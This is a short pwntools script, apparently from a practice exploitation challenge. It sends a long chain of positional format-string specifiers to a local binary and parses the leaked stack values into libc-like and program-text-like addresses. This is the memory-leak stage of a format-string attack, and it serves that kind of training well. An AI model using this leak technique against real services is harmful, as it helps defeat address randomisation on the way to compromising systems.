from pwn import *
import re

elf_path = "./8-fs-aw-64"
prompt = b"Please type your name first:"
UPPER = 240  # increase if needed

# Build a labeled probe like: IDX001=%1$p IDX002=%2$p ...
probe = b" ".join([f"IDX{i:03d}=%{i}$p".encode() for i in range(1, UPPER+1)])

p = process(elf_path)
p.sendlineafter(prompt, probe)
p.recvuntil(b"Hello ")
line = p.recvline().strip()           # the line with all the leaks

# Extract pairs: (index, hexstring)
pairs = re.findall(rb'IDX(\d{3})=(0x[0-9a-fA-F]+|\(nil\))', line)

results = []
for idx_b, val_b in pairs:
    idx = int(idx_b)
    if val_b == b'(nil)':
        continue
    v = int(val_b, 16)
    results.append((idx, v))

# Heuristics to separate libc-like vs binary-like
libc_like = [(i,v) for i,v in results if (v >> 40) == 0x7f]  # 0x00007f...
text_like = [(i,v) for i,v in results if (v & 0xfff000) == 0x400000]  # non-PIE .text-ish

print("[*] libc-ish (top 10):", [(i, hex(v)) for i,v in libc_like[:10]])
print("[*] text-ish (top 10):", [(i, hex(v)) for i,v in text_like[:10]])
